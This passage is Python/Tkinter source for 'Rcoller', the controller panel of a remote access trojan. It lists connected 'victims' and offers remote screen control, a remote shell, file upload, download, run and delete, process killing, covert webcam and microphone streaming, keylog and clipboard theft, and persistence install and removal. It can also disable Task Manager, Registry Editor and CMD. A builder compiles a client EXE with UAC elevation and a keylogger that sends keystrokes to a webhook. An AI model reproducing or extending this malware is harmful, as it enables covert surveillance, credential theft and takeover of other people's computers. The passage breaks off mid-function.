        if not self.mouse_on:
            return
        self.v.js({"t": "mi", "e": "wheel", "d": 120 if e.delta > 0 else -120})

    def _mods(self, state):
        for mask, vk, attr in ((0x1, 160, "shift"), (0x4, 162, "ctrl"),
                               (0x20000, 164, "alt")):
            want = bool(state & mask)
            if want != getattr(self, attr):
                setattr(self, attr, want)
                self.v.js({"t": "ki", "vk": vk, "up": not want})

    def _vk(self, ks):
        if ks in KS_VK:
            return KS_VK[ks]
        if len(ks) == 1:
            c = ks.lower()
            if "a" <= c <= "z":
                return ord(c.upper())
            if "0" <= c <= "9":
                return ord(c)
        return 0

    def _press(self, ks):
        sym = KS_SYM.get(ks)
        if sym:
            vk, need = sym
            if need and not self.shift:
                self.shift = True
                self.auto_shift = True
                self.v.js({"t": "ki", "vk": 160, "up": False})
            self.v.js({"t": "ki", "vk": vk, "up": False})
            return
        vk = self._vk(ks)
        if vk:
            self.v.js({"t": "ki", "vk": vk, "up": False})

    def _release(self, ks):
        sym = KS_SYM.get(ks)
        if sym:
            self.v.js({"t": "ki", "vk": sym[0], "up": True})
            if self.auto_shift:
                self.auto_shift = False
                self.shift = False
                self.v.js({"t": "ki", "vk": 160, "up": True})
            return
        vk = self._vk(ks)
        if vk:
            self.v.js({"t": "ki", "vk": vk, "up": True})

    def on_key(self, e):
        if not self.key_on:
            return "break"
        self._mods(e.state)
        if e.keysym in ("Shift_L", "Shift_R", "Control_L", "Control_R",
                        "Alt_L", "Alt_R"):
            return "break"
        self._press(e.keysym)
        return "break"

    def on_key_up(self, e):
        if not self.key_on:
            return "break"
        if e.keysym in ("Shift_L", "Shift_R", "Control_L", "Control_R",
                        "Alt_L", "Alt_R"):
            attr = ("shift" if "Shift" in e.keysym else
                    "ctrl" if "Control" in e.keysym else "alt")
            if getattr(self, attr):
                setattr(self, attr, False)
                vk = 160 if attr == "shift" else 162 if attr == "ctrl" else 164
                self.v.js({"t": "ki", "vk": vk, "up": True})
            return "break"
        self._release(e.keysym)
        return "break"

    def set_shot(self, payload):
        try:
            img = tk.PhotoImage(data=base64.b64encode(payload).decode())
        except Exception:
            return
        w = max(240, self.disp.winfo_width())
        h = max(240, self.disp.winfo_height())
        k = max(1, min(img.width() // w, img.height() // h))
        if k > 1:
            img = img.subsample(k)
        self.k = k
        self.photo = img
        self.disp.configure(image=img)

    def set_geom(self, d):
        self.step = max(1, int(d.get("s", 1)))
        self.ox = int(d.get("x", 0))
        self.oy = int(d.get("y", 0))


class ShellWin(ToolWin):
    tool = "shell"
    label = "Shell"

    def build(self):
        self.out = tk.Text(self, font=self.app.mono, wrap="word",
                           borderwidth=0, padx=8, pady=6, bg=P["log_bg"],
                           fg=P["log_fg"], insertbackground=P["text"])
        self.out.pack(fill="both", expand=True, padx=10, pady=(10, 0))
        row = ttk.Frame(self, style="TFrame")
        row.pack(fill="x", padx=10, pady=8)
        self.cmd = tk.StringVar()
        e = ttk.Entry(row, textvariable=self.cmd)
        e.pack(side="left", fill="x", expand=True)
        e.bind("<Return>", lambda ev: self.run())
        ttk.Button(row, text="Run", style="Accent.TButton",
                   command=self.run).pack(side="left", padx=6)
        e.focus_set()

    def run(self):
        c = self.cmd.get()
        if not c:
            return
        self.out.insert("end", "\n> %s\n" % c)
        self.out.see("end")
        self.v.js({"t": "sh", "c": c})
        self.cmd.set("")

    def feed(self, text):
        self.out.insert("end", text)
        self.out.see("end")


class ProcsWin(ToolWin):
    tool = "procs"
    label = "Processes"

    def build(self):
        top = ttk.Frame(self, style="TFrame")
        top.pack(fill="x", padx=10, pady=8)
        ttk.Button(top, text="Refresh", command=self.refresh).pack(side="left")
        ttk.Button(top, text="Kill", command=self.kill).pack(side="left",
                                                             padx=6)
        self.ps = ttk.Treeview(self, columns=("p", "pid"), show="headings")
        self.ps.heading("p", text="Process")
        self.ps.heading("pid", text="PID")
        self.ps.column("p", width=520)
        self.ps.column("pid", width=90)
        self.ps.pack(fill="both", expand=True, padx=10, pady=(0, 10))
        self.refresh()

    def refresh(self):
        self.v.js({"t": "ps"})

    def kill(self):
        row = self.ps.focus()
        if row:
            self.v.js({"t": "kill", "p": self.ps.item(row, "values")[1]})

    def feed(self, txt):
        self.ps.delete(*self.ps.get_children())
        for line in txt.splitlines():
            parts = [p.strip('"') for p in line.split('","')]
            if len(parts) >= 2:
                self.ps.insert("", "end", values=(parts[0], parts[1]))


class FilesWin(ToolWin):
    tool = "files"
    label = "Files"

    def build(self):
        self.path = tk.StringVar(value="C:\\")
        self.dl = None
        top = ttk.Frame(self, style="TFrame")
        top.pack(fill="x", padx=10, pady=8)
        ttk.Entry(top, textvariable=self.path).pack(side="left", fill="x",
                                                    expand=True)
        ttk.Button(top, text="Go", command=self.go).pack(side="left", padx=4)
        ttk.Button(top, text="Up", command=self.up).pack(side="left")
        ttk.Button(top, text="Mkdir", command=self.mkdir).pack(side="left",
                                                               padx=4)
        self.tree = ttk.Treeview(self, columns=("s",), show="tree headings")
        self.tree.heading("#0", text="Name")
        self.tree.heading("s", text="Size")
        self.tree.column("#0", width=520)
        self.tree.column("s", width=100, anchor="e")
        self.tree.pack(fill="both", expand=True, padx=10, pady=(0, 10))
        self.tree.bind("<Double-1>", self.open)
        self.tree.bind("<Button-3>", self.menu_pop)
        self.fm = tk.Menu(self, tearoff=0)
        self.fm.add_command(label="Download", command=self.download)
        self.fm.add_command(label="Upload here", command=self.upload)
        self.fm.add_command(label="Run", command=self.run)
        self.fm.add_command(label="Delete", command=self.delete)
        self.go()

    def go(self):
        self.v.js({"t": "ls", "p": self.path.get()})

    def up(self):
        p = self.path.get().rstrip("\\")
        if len(p) > 2:
            self.path.set(os.path.dirname(p) or "C:\\")
            self.go()

    def mkdir(self):
        n = simpledialog.askstring("New folder", "Name:", parent=self)
        if n:
            self.v.js({"t": "mkdir", "p": os.path.join(self.path.get(), n)})

    def sel(self):
        row = self.tree.focus()
        if not row:
            return None
        return os.path.join(self.path.get(), self.tree.item(row, "text"))

    def open(self, e=None):
        row = self.tree.focus()
        if not row:
            return
        name = self.tree.item(row, "text")
        if not self.tree.item(row, "values")[0]:
            self.path.set(os.path.join(self.path.get(), name))
            self.go()
        else:
            self.run()

    def menu_pop(self, e):
        row = self.tree.identify_row(e.y)
        if row:
            self.tree.selection_set(row)
            try:
                self.fm.tk_popup(e.x_root, e.y_root)
            finally:
                self.fm.grab_release()

    def download(self):
        p = self.sel()
        if p:
            self.v.js({"t": "dl", "p": p})

    def run(self):
        p = self.sel()
        if p:
            self.v.js({"t": "run", "p": p})

    def delete(self):
        p = self.sel()
        if p and messagebox.askyesno("Delete", p, parent=self):
            self.v.js({"t": "del", "p": p})

    def upload(self):
        p = filedialog.askopenfilename(parent=self)
        if not p:
            return
        name = os.path.basename(p)
        self.v.js({"t": "upstart", "p": os.path.join(self.path.get(), name),
                   "id": name})
        try:
            with open(p, "rb") as f:
                while True:
                    b = f.read(65536)
                    if not b:
                        break
                    self.v.send("U", b)
        except Exception as e:
            messagebox.showerror("Upload", str(e), parent=self)
            self.v.js({"t": "dlcancel"})
            return
        self.v.js({"t": "upend"})
        self.app.status.set("uploaded %s" % name)

    def feed(self, d):
        self.tree.delete(*self.tree.get_children())
        self.path.set(d.get("p", ""))
        if d.get("e"):
            self.app.logline("[!] %s" % d["e"])
        for it in d.get("i", []):
            self.tree.insert("", "end", text=it["n"],
                             values=("" if it["d"] else fmt_size(it["s"])))

    def on_close(self):
        if self.dl:
            try:
                self.dl.close()
            except Exception:
                pass
            self.dl = None

    def dl_start(self, d):
        p = filedialog.asksaveasfilename(parent=self,
                                         initialfile=d.get("n", "file.bin"))
        if not p:
            self.v.js({"t": "dlcancel"})
            return False
        try:
            if self.dl:
                self.dl.close()
            self.dl = open(p, "wb")
        except Exception as e:
            self.app.logline("[!] %s" % e)
            self.v.js({"t": "dlcancel"})
            return False
        return True

    def dl_end(self):
        if self.dl:
            try:
                self.dl.close()
            except Exception:
                pass
            self.dl = None


class CamWin(ToolWin):
    tool = "cam"
    label = "Webcam"

    def build(self):
        self.photo = None
        self.n = 0
        self.nbytes = 0
        self.t0 = time.time()
        bar = ttk.Frame(self, style="TFrame")
        bar.pack(fill="x", padx=10, pady=(8, 0))
        ttk.Label(bar, text="Cam #", style="Muted.TLabel").pack(side="left")
        self.idx = tk.StringVar(value="0")
        cb = ttk.Combobox(bar, textvariable=self.idx, width=3,
                          state="readonly",
                          values=("0", "1", "2", "3", "4", "5", "6", "7",
                                  "8", "9"))
        cb.pack(side="left", padx=4)
        ttk.Button(bar, text="Start / retry",
                   command=self.start).pack(side="left")
        ttk.Label(bar, text="status appears below",
                  style="Muted.TLabel").pack(side="left", padx=8)
        self.lbl = ttk.Label(self, style="TLabel", anchor="center")
        self.lbl.pack(fill="both", expand=True, padx=10, pady=10)
        self.note = ttk.Label(self, style="Muted.TLabel", text="waiting")
        self.note.pack(anchor="w", padx=10, pady=(0, 8))
        self.v.cam = True
        self.start()

    def _index(self):
        try:
            return max(0, int(str(self.idx.get()).strip() or 0))
        except Exception:
            return 0

    def start(self):
        try:
            i = self._index()
            self.n = 0
            self.nbytes = 0
            self.t0 = time.time()
            self.note.configure(text="requesting camera %d" % i)
            self.v.js({"t": "cam", "i": i})
        except Exception as e:
            try:
                self.note.configure(text="start failed: %s" % e)
            except Exception:
                pass

    def on_close(self):
        self.v.cam = False
        try:
            self.v.js({"t": "camoff"})
        except Exception:
            pass

    def status(self, msg):
        try:
            self.note.configure(text=str(msg))
        except Exception:
            pass

    def feed(self, payload):
        try:
            img = tk.PhotoImage(data=base64.b64encode(payload).decode())
            self.n += 1
            self.nbytes += len(payload)
            self.photo = img
            self.lbl.configure(image=img)
            dt = max(0.1, time.time() - self.t0)
            self.note.configure(text="%d frames, %.1f fps, %.0f KB/s"
                                % (self.n, self.n / dt,
                                   self.nbytes / 1024.0 / dt))
        except Exception as e:
            try:
                self.note.configure(text="decode failed (%d B): %s"
                                    % (len(payload), e))
            except Exception:
                pass


class AudioWin(ToolWin):
    tool = "audio"
    label = "Audio"

    def build(self):
        self.geometry("520x200")
        self.wav = []
        top = ttk.Frame(self, style="TFrame")
        top.pack(fill="x", padx=10, pady=10)
        ttk.Button(top, text="Save WAV", command=self.save).pack(side="left")
        self.note = ttk.Label(self, style="Muted.TLabel",
                              text="16 kHz mono PCM, streaming")
        self.note.pack(anchor="w", padx=10)
        self.v.mic = True
        self.v.js({"t": "mic"})

    def on_close(self):
        self.v.mic = False
        self.v.js({"t": "micoff"})

    def feed(self, payload):
        self.wav.append(payload)
        self.note.configure(text="receiving: %.1f s"
                            % (sum(len(x) for x in self.wav) / 32000.0))

    def save(self):
        if not self.wav:
            return
        p = filedialog.asksaveasfilename(parent=self, defaultextension=".wav")
        if not p:
            return
        data = b"".join(self.wav)
        hdr = (b"RIFF" + struct.pack("<I", 36 + len(data)) + b"WAVEfmt "
               + struct.pack("<IHHIIHH", 16, 1, 1, 16000, 32000, 2, 16)
               + b"data" + struct.pack("<I", len(data)))
        with open(p, "wb") as f:
            f.write(hdr + data)
        self.app.status.set("saved " + p)


TOOLS = {"screen": ScreenWin, "shell": ShellWin, "procs": ProcsWin,
         "files": FilesWin, "cam": CamWin, "audio": AudioWin}


class App:
    def __init__(self, root):
        self.root = root
        root.title("Rcoller")
        root.geometry("1180x740")
        root.minsize(980, 620)
        self.victims = {}
        self.sel = None
        self.srv = None
        self.page = "devices"
        self.bc = None
        self.kl_after = None

        self._vars()
        try:
            self.port = int(self.v_port.get())
        except Exception:
            self.port = 4444
        self.v_port_field.set(str(self.port))

        self._style()
        self._layout()
        self.apply_theme()
        root.protocol("WM_DELETE_WINDOW", self.quit)
        self.start_server()

    def post(self, fn, *args):
        try:
            if self.root.winfo_exists():
                self.root.after(0, fn, *args)
        except Exception:
            pass

    def _vars(self):
        b = UI["build"]
        self.v_port = tk.StringVar(value=b["port"])
        self.v_port_field = tk.StringVar(value=b["port"])
        self.v_name = tk.StringVar(value=b["name"])
        self.v_host = tk.StringVar(value=b["host"])
        self.v_webhook = tk.StringVar(value=b["webhook"])
        self.v_webhook2 = tk.StringVar(value=b["webhook2"])
        self.v_loc = tk.StringVar(value=b["loc"])
        self.v_admin = tk.BooleanVar(value=b.get("admin", "1") == "1")
        self.v_keylog = tk.BooleanVar(value=b.get("keylog", "0") == "1")
        self.v_kl_letters = tk.BooleanVar(value=b.get("kl_letters") == "1")
        self.v_kl_numbers = tk.BooleanVar(value=b.get("kl_numbers") == "1")
        self.v_kl_special = tk.BooleanVar(value=b.get("kl_special") == "1")
        self.v_kl_ctrl = tk.BooleanVar(value=b.get("kl_ctrl") == "1")
        self.v_kl_tabs = tk.BooleanVar(value=b.get("kl_tabs") == "1")
        self.v_cam = tk.BooleanVar(value=b.get("cam", "0") == "1")
        self.v_mic = tk.BooleanVar(value=b.get("mic", "0") == "1")
        self.v_console = tk.BooleanVar(value=b.get("console", "0") == "1")
        self.v_dual = tk.BooleanVar(value=b.get("dual", "0") == "1")
        self.v_theme = tk.StringVar(value=LABEL_THEMES.get(UI["theme"], "Dark"))
        self.v_accent = tk.StringVar(value=UI["accent"])
        self.v_font = tk.IntVar(value=UI["font"])
        self.l_webhook = tk.StringVar()
        self.l_webhook2 = tk.StringVar()
        self.status = tk.StringVar(value="Idle")

    def _style(self):
        self.st = ttk.Style()
        try:
            self.st.theme_use("clam")
        except Exception:
            pass
        self.base = tkfont.Font(family=FAM, size=UI["font"])
        self.small = tkfont.Font(family=FAM, size=max(8, UI["font"] - 1))
        self.bold = tkfont.Font(family=FAM, size=UI["font"] + 1,
                                weight="bold")
        self.mono = tkfont.Font(family="Consolas", size=UI["font"] - 1)
        self.credit_font = tkfont.Font(family=FAM, size=max(8, UI["font"] - 1),
                                       underline=True)

    def _layout(self):
        self.bar = ttk.Frame(self.root, style="Panel.TFrame")
        self.bar.pack(fill="x", side="bottom")
        ttk.Label(self.bar, textvariable=self.status,
                  style="Muted.TLabel").pack(side="left", padx=10, pady=4)

        self.shell = ttk.Frame(self.root, style="TFrame")
        self.shell.pack(fill="both", expand=True)

        self.side = ttk.Frame(self.shell, style="Panel.TFrame", width=200)
        self.side.pack(side="left", fill="y")
        self.side.pack_propagate(False)

        self.brand = ttk.Frame(self.side, style="Panel.TFrame")
        self.brand.pack(fill="x", pady=(14, 12), padx=12)
        ttk.Label(self.brand, text="Rcoller", style="Brand.TLabel").pack()
        self.credit = ttk.Label(self.brand, text=CREDIT, style="Credit.TLabel",
                                cursor="hand2")
        self.credit.pack(pady=(2, 0))
        self.credit.bind("<Button-1>", lambda e: self.open_credit())
        self.credit.bind("<Enter>", lambda e: self.credit.configure(
            style="CreditHover.TLabel"))
        self.credit.bind("<Leave>", lambda e: self.credit.configure(
            style="Credit.TLabel"))

        self.navbtns = {}
        for key, label in NAV:
            b = ttk.Button(self.side, text=label, style="Nav.TButton",
                           command=lambda k=key: self.show(k))
            b.pack(fill="x", padx=10, pady=2)
            self.navbtns[key] = b

        ttk.Label(self.side, text="LISTEN PORT", style="Muted.TLabel").pack(
            anchor="w", padx=14, pady=(14, 2))
        ttk.Entry(self.side, textvariable=self.v_port_field, width=8).pack(
            anchor="w", padx=14)
        ttk.Button(self.side, text="Apply", command=self.apply_port).pack(
            anchor="w", padx=14, pady=6)

        self.body = ttk.Frame(self.shell, style="TFrame")
        self.body.pack(side="left", fill="both", expand=True, padx=12, pady=10)

        self.header = ttk.Frame(self.body, style="TFrame")
        self.header.pack(fill="x")
        self.title = ttk.Label(self.header, text="Devices", style="H1.TLabel")
        self.title.pack(side="left")

        self.pages = {}
        for key in ("devices", "keylog", "build", "settings"):
            self.pages[key] = ttk.Frame(self.body, style="TFrame")

        self.build_devices()
        self.build_keylog()
        self.build_page()
        self.build_settings()
        self.show("devices")

    def apply_theme(self):
        P.update(THEMES[UI["theme"]])
        P["accent"] = ACCENTS.get(UI["accent"], ACCENTS["Violet"])
        st = self.st
        self.root.configure(bg=P["bg"])
        st.configure(".", font=self.base, background=P["bg"],
                     foreground=P["text"])
        st.configure("TFrame", background=P["bg"])
        st.configure("Panel.TFrame", background=P["panel"])
        st.configure("Card.TFrame", background=P["panel"], borderwidth=1,
                     relief="solid")
        st.configure("TLabel", background=P["bg"], foreground=P["text"])
        st.configure("Panel.TLabel", background=P["panel"],
                     foreground=P["text"])
        st.configure("Card.TLabel", background=P["panel"],
                     foreground=P["text"])
        st.configure("Brand.TLabel", background=P["panel"],
                     foreground=P["text"], font=self.bold)
        st.configure("Muted.TLabel", background=P["bg"], foreground=P["muted"],
                     font=self.small)
        st.configure("Credit.TLabel", background=P["panel"],
                     foreground=P["muted"], font=self.small)
        st.configure("CreditHover.TLabel", background=P["panel"],
                     foreground=P["accent"], font=self.credit_font)
        st.configure("H1.TLabel", background=P["bg"], foreground=P["text"],
                     font=self.bold)
        st.configure("TButton", background=P["panel2"], foreground=P["text"],
                     borderwidth=0, padding=(10, 6))
        st.map("TButton", background=[("active", P["hover"])])
        st.configure("Accent.TButton", background=P["accent"],
                     foreground=P["accent_text"], borderwidth=0,
                     padding=(12, 7))
        st.map("Accent.TButton", background=[("active", P["hover"])])
        st.configure("Nav.TButton", background=P["panel"], foreground=P["text"],
                     anchor="w", padding=(10, 7), borderwidth=0)
        st.map("Nav.TButton", background=[("active", P["hover"])])
        st.configure("NavOn.TButton", background=P["panel2"],
                     foreground=P["accent"], anchor="w", padding=(10, 7),
                     borderwidth=0)
        st.map("NavOn.TButton", background=[("active", P["hover"])])
        st.configure("TEntry", fieldbackground=P["panel2"],
                     foreground=P["text"], borderwidth=0, padding=6)
        st.configure("TCheckbutton", background=P["bg"], foreground=P["text"])
        st.configure("Card.TCheckbutton", background=P["panel"],
                     foreground=P["text"])
        st.configure("TCombobox", fieldbackground=P["panel2"],
                     foreground=P["text"], borderwidth=0, padding=5)
        st.configure("Treeview", background=P["panel"],
                     fieldbackground=P["panel"], foreground=P["text"],
                     borderwidth=0, rowheight=24)
        st.configure("Treeview.Heading", background=P["panel2"],
                     foreground=P["muted"], borderwidth=0)
        st.map("Treeview", background=[("selected", P["accent"])],
               foreground=[("selected", P["accent_text"])])
        st.configure("Vertical.TScrollbar", background=P["panel2"],
                     troughcolor=P["bg"], borderwidth=0, arrowsize=12)
        self.log.configure(bg=P["log_bg"], fg=P["log_fg"],
                           insertbackground=P["text"])
        for f in self.pages.values():
            self.recolor(f)
        for v in self.victims.values():
            for w in list(v.wins.values()):
                try:
                    w.retheme()
                except Exception:
                    pass

    def recolor(self, w):
        for c in w.winfo_children():
            try:
                if isinstance(c, tk.Text):
                    c.configure(bg=P["log_bg"], fg=P["log_fg"],
                                insertbackground=P["text"])
            except Exception:
                pass
            self.recolor(c)

    def show(self, key):
        for f in self.pages.values():
            f.pack_forget()
        self.pages[key].pack(fill="both", expand=True, pady=(8, 0))
        self.title.configure(text=TITLES.get(key, key.capitalize()))
        for k, b in self.navbtns.items():
            b.configure(style="NavOn.TButton" if k == key else "Nav.TButton")
        self.page = key
        if key == "keylog":
            self.kl_start_poll()
        else:
            self.kl_stop_poll()

    def build_devices(self):
        f = self.pages["devices"]
        left = ttk.Frame(f, style="TFrame")
        left.pack(side="left", fill="both", expand=True)
        self.tree = ttk.Treeview(left, columns=("u", "h", "a"),
                                 show="tree headings", height=18)
        self.tree.heading("#0", text="Device")
        self.tree.heading("u", text="User")
        self.tree.heading("h", text="Host")
        self.tree.heading("a", text="Admin")
        self.tree.column("#0", width=200)
        self.tree.column("u", width=120)
        self.tree.column("h", width=140)
        self.tree.column("a", width=60)
        self.tree.pack(fill="both", expand=True)
        self.tree.bind("<<TreeviewSelect>>", self.on_select)
        self.tree.bind("<Button-3>", self.on_menu)
        self.tree.bind("<Double-1>", lambda e: self.open_tool("screen"))

        self.menu = tk.Menu(self.root, tearoff=0)
        items = (("Screen", lambda: self.open_tool("screen")),
                 ("Shell", lambda: self.open_tool("shell")),
                 ("Files", lambda: self.open_tool("files")),
                 ("Processes", lambda: self.open_tool("procs")),
                 ("Webcam", lambda: self.open_tool("cam")),
                 ("Audio", lambda: self.open_tool("audio")),
                 ("Keylog", lambda: self.show("keylog")),
                 ("Send message", self.ask_msg),
                 ("Clipboard set", self.ask_clip),
                 ("Clipboard get", self.get_clip),
                 ("Black screen", self.black),
                 ("Client log", self.client_log),
                 (None, None),
                 ("Install / persist", self.install),
                 ("Re-apply persistence", self.persist),
                 ("Remove persistence", self.unpersist),
                 ("Selfdestruct (clean, stays connected)", self.selfdestruct),
                 ("Full remove (kills client)", self.remove))
        for label, cmd in items:
            if label is None:
                self.menu.add_separator()
            else:
                self.menu.add_command(label=label, command=cmd)
        pol = tk.Menu(self.menu, tearoff=0)
        for label, key in (("Task Manager", "DisableTaskMgr"),
                           ("Registry Editor", "DisableRegistryTools"),
                           ("Command Prompt", "DisableCMD")):
            pol.add_command(label=label + " on",
                            command=lambda k=key: self.policy(k, True))
            pol.add_command(label=label + " off",
                            command=lambda k=key: self.policy(k, False))
        self.menu.add_cascade(label="Policy", menu=pol)

        right = ttk.Frame(f, style="Card.TFrame", width=330)
        right.pack(side="left", fill="y", padx=(10, 0))
        right.pack_propagate(False)
        ttk.Label(right, text="Session log", style="Card.TLabel").pack(
            anchor="w", padx=10, pady=(10, 4))
        self.log = tk.Text(right, font=self.mono, wrap="word", height=24,
                           borderwidth=0, padx=8, pady=6)
        self.log.pack(fill="both", expand=True, padx=8, pady=(0, 10))

    def logline(self, text):
        try:
            self.log.insert("end", text + "\n")
            self.log.see("end")
        except Exception:
            pass

    def open_credit(self):
        try:
            webbrowser.open(GITHUB_URL)
        except Exception:
            self.status.set(GITHUB_URL)

    def on_select(self, e=None):
        s = self.tree.selection()
        self.sel = self.victims.get(s[0]) if s else None

    def on_menu(self, e):
        row = self.tree.identify_row(e.y)
        if row:
            self.tree.selection_set(row)
            self.on_select()
            try:
                self.menu.tk_popup(e.x_root, e.y_root)
            finally:
                self.menu.grab_release()

    def add(self, v):
        vals = (v.info.get("user", "?"), v.info.get("host", "?"),
                "yes" if v.info.get("admin") else "no")
        if v.iid in self.victims:
            self.victims[v.iid] = v
            self.tree.item(v.iid, text=v.info.get("name", "?"), values=vals)
            return
        self.victims[v.iid] = v
        self.tree.insert("", "end", iid=v.iid, text=v.info.get("name", "?"),
                         values=vals)
        self.logline("[+] %s @ %s -> %s" % (vals[0], vals[1],
                                           v.info.get("target", "?")))

    def gone(self, v):
        v.alive = False
        for w in list(v.wins.values()):
            try:
                w.close()
            except Exception:
                pass
        v.wins = {}
        self.victims.pop(v.iid, None)
        try:
            self.tree.delete(v.iid)
        except Exception:
            pass
        if self.sel is v:
            self.sel = None
        self.logline("[-] %s" % v.info.get("name", "client"))

    def open_tool(self, tool, v=None):
        v = v or self.sel
        if not v:
            self.status.set("select a device first")
            return
        w = v.wins.get(tool)
        if w is not None and w.winfo_exists():
            w.deiconify()
            w.lift()
            w.focus_force()
            return
        cls = TOOLS.get(tool)
        if not cls:
            return
        try:
            v.wins[tool] = cls(self, v)
        except Exception as e:
            self.logline("[!] %s" % e)

    def on_frame(self, v, code, payload):
        try:
            if code == "H":
                try:
                    v.info = json.loads(payload.decode("utf-8", "replace"))
                except Exception:
                    v.info = {}
                v.iid = "%s:%s" % (v.addr[0], v.addr[1])
                self.add(v)
            elif code == "J":
                try:
                    self.js_dispatch(v, json.loads(payload.decode(
                        "utf-8", "replace")))
                except Exception:
                    pass
            elif code == "S":
                w = v.wins.get("screen")
                if w:
                    w.set_shot(payload)
            elif code == "C":
                w = v.wins.get("cam")
                if w:
                    w.feed(payload)
            elif code == "M":
                w = v.wins.get("audio")
                if w:
                    w.feed(payload)
            elif code == "B":
                w = v.wins.get("files")
                if w and w.dl:
                    try:
                        w.dl.write(payload)
                    except Exception:
                        pass
        except Exception:
            pass

    def js_dispatch(self, v, d):
        t = d.get("t")
        if t == "log":
            self.logline(d.get("o", ""))
        elif t == "note":
            self.status.set(d.get("o", ""))
            self.logline("[*] %s" % d.get("o", ""))
        elif t == "err":
            self.logline("[!] %s" % d.get("o", ""))
        elif t == "sh":
            w = v.wins.get("shell")
            if w:
                w.feed(d.get("o", ""))
        elif t == "ps":
            w = v.wins.get("procs")
            if w:
                w.feed(d.get("o", ""))
        elif t == "ls":
            w = v.wins.get("files")
            if w:
                w.feed(d.get("o", {}))
        elif t == "geom":
            w = v.wins.get("screen")
            if w:
                w.set_geom(d)
        elif t == "kl":
            self.kl_show(d.get("o", ""))
        elif t == "camstat":
            self.logline("[cam] %s" % d.get("o", ""))
            w = v.wins.get("cam")
            if w:
                w.status(d.get("o", ""))
        elif t == "clip":
            ok = bool(d.get("o"))
            self.status.set("clipboard set" if ok else "clipboard failed")
            self.logline("[*] clipboard %s" % ("set" if ok else "failed"))
        elif t == "getclip":
            self.logline("[clip] %s" % d.get("o", "")[:200])
        elif t == "dlstart":
            w = v.wins.get("files")
            if w:
                w.dl_start(d)
        elif t == "dlend":
            w = v.wins.get("files")
            if w:
                w.dl_end()
            self.status.set("download done")
        elif t == "bye":
            self.logline("[*] %s removed" % v.info.get("name"))
            self.gone(v)

    def build_keylog(self):
        f = self.pages["keylog"]
        top = ttk.Frame(f, style="TFrame")
        top.pack(fill="x")
        ttk.Button(top, text="Refresh",
                   command=self.kl_refresh).pack(side="left")
        ttk.Button(top, text="Clear", command=self.kl_clear).pack(side="left",
                                                                 padx=6)
        ttk.Label(top, style="Muted.TLabel",
                  text="live from client buffer").pack(side="left", padx=8)
        self.kl_txt = tk.Text(f, font=self.mono, wrap="word", borderwidth=0,
                              padx=8, pady=6)
        self.kl_txt.pack(fill="both", expand=True, pady=8)

    def kl_refresh(self):
        if self.sel:
            self.sel.js({"t": "klget"})

    def kl_clear(self):
        self.kl_txt.delete("1.0", "end")
        if self.sel:
            self.sel.js({"t": "klclear"})

    def kl_show(self, text):
        self.kl_txt.delete("1.0", "end")
        self.kl_txt.insert("end", text)
        self.kl_txt.see("end")

    def kl_start_poll(self):
        self.kl_stop_poll()
        self.kl_tick()

    def kl_tick(self):
        if self.page != "keylog":
            return
        if self.sel:
            self.sel.js({"t": "klget"})
        self.kl_after = self.root.after(1200, self.kl_tick)

    def kl_stop_poll(self):
        if self.kl_after:
            try:
                self.root.after_cancel(self.kl_after)
            except Exception:
                pass
            self.kl_after = None

    def build_page(self):
        f = self.pages["build"]
        left = ttk.Frame(f, style="Card.TFrame")
        left.pack(side="left", fill="y", padx=(0, 10))
        right = ttk.Frame(f, style="Card.TFrame")
        right.pack(side="left", fill="both", expand=True)

        def field(parent, label, var, hint=""):
            ttk.Label(parent, text=label, style="Card.TLabel").pack(
                anchor="w", padx=12, pady=(10, 2))
            ttk.Entry(parent, textvariable=var).pack(fill="x", padx=12)
            if hint:
                ttk.Label(parent, text=hint, style="Card.TLabel",
                          font=self.small).pack(anchor="w", padx=12)

        ttk.Label(left, text="Build", style="Card.TLabel",
                  font=self.bold).pack(anchor="w", padx=12, pady=(12, 0))
        field(left, "Port", self.v_port, "controller listen port")
        field(left, "File name", self.v_name, "no .exe")
        field(left, "Host", self.v_host,
              "your IP; empty = LAN discovery (dualhook: loopback)")
        field(left, "Webhook", self.v_webhook, "keylog target")
        field(left, "Webhook 2", self.v_webhook2, "optional")
        ttk.Label(left, text="Install dir", style="Card.TLabel").pack(
            anchor="w", padx=12, pady=(10, 2))
        ttk.Combobox(left, textvariable=self.v_loc, values=("Temp", "Appdata"),
                     state="readonly").pack(fill="x", padx=12)
        for text, var in (("Elevate (UAC)", self.v_admin),
                          ("Keylogger", self.v_keylog),
                          ("Webcam (cv2)", self.v_cam),
                          ("Microphone", self.v_mic),
                          ("Client debug console", self.v_console),
                          ("Dualhook (panel + client)", self.v_dual)):
            ttk.Checkbutton(left, text=text, variable=var,
                            style="Card.TCheckbutton").pack(anchor="w",
                                                            padx=12,
                                                            pady=(8, 0))

        cap = ttk.Frame(left, style="Card.TFrame")
        cap.pack(fill="x", padx=12, pady=(10, 0))
        ttk.Label(cap, text="Keylog capture", style="Card.TLabel",
                  font=self.small).pack(anchor="w", pady=(4, 2))
        for text, var in (("Letters", self.v_kl_letters),
                          ("Numbers", self.v_kl_numbers),
                          ("Special characters", self.v_kl_special),
                          ("Ctrl combinations", self.v_kl_ctrl),
                          ("Tabs / control keys", self.v_kl_tabs)):
            ttk.Checkbutton(cap, text=text, variable=var,
                            style="Card.TCheckbutton").pack(anchor="w")

        ttk.Button(left, text="Build EXE", style="Accent.TButton",
                   command=self.build).pack(fill="x", padx=12, pady=14)

        ttk.Label(right, text="Compiler output", style="Card.TLabel",
                  font=self.bold).pack(anchor="w", padx=12, pady=(12, 4))
        self.out = tk.Text(right, font=self.mono, wrap="word", borderwidth=0,
                           padx=8, pady=6)
        self.out.pack(fill="both", expand=True, padx=12, pady=(0, 12))

    def save_build_defaults(self):
        for k, var in (("port", self.v_port), ("name", self.v_name),
                       ("host", self.v_host), ("webhook", self.v_webhook),
                       ("webhook2", self.v_webhook2), ("loc", self.v_loc)):
            UI["build"][k] = var.get()
        for k, var in (("kl_letters", self.v_kl_letters),
                       ("kl_numbers", self.v_kl_numbers),
                       ("kl_special", self.v_kl_special),
                       ("kl_ctrl", self.v_kl_ctrl),
                       ("kl_tabs", self.v_kl_tabs),
                       ("admin", self.v_admin), ("keylog", self.v_keylog),
                       ("cam", self.v_cam), ("mic", self.v_mic),
                       ("console", self.v_console), ("dual", self.v_dual)):
            UI["build"][k] = "1" if var.get() else "0"
        save_ui()
        self.status.set("build defaults saved")

    def blog(self, text):
        self.out.insert("end", text + "\n")
        self.out.see("end")

    def build(self):
        try:
            port = int(self.v_port.get())
        except Exception:
            messagebox.showerror("Rcoller", "Bad port")
            return
        if not 1 <= port <= 65535:
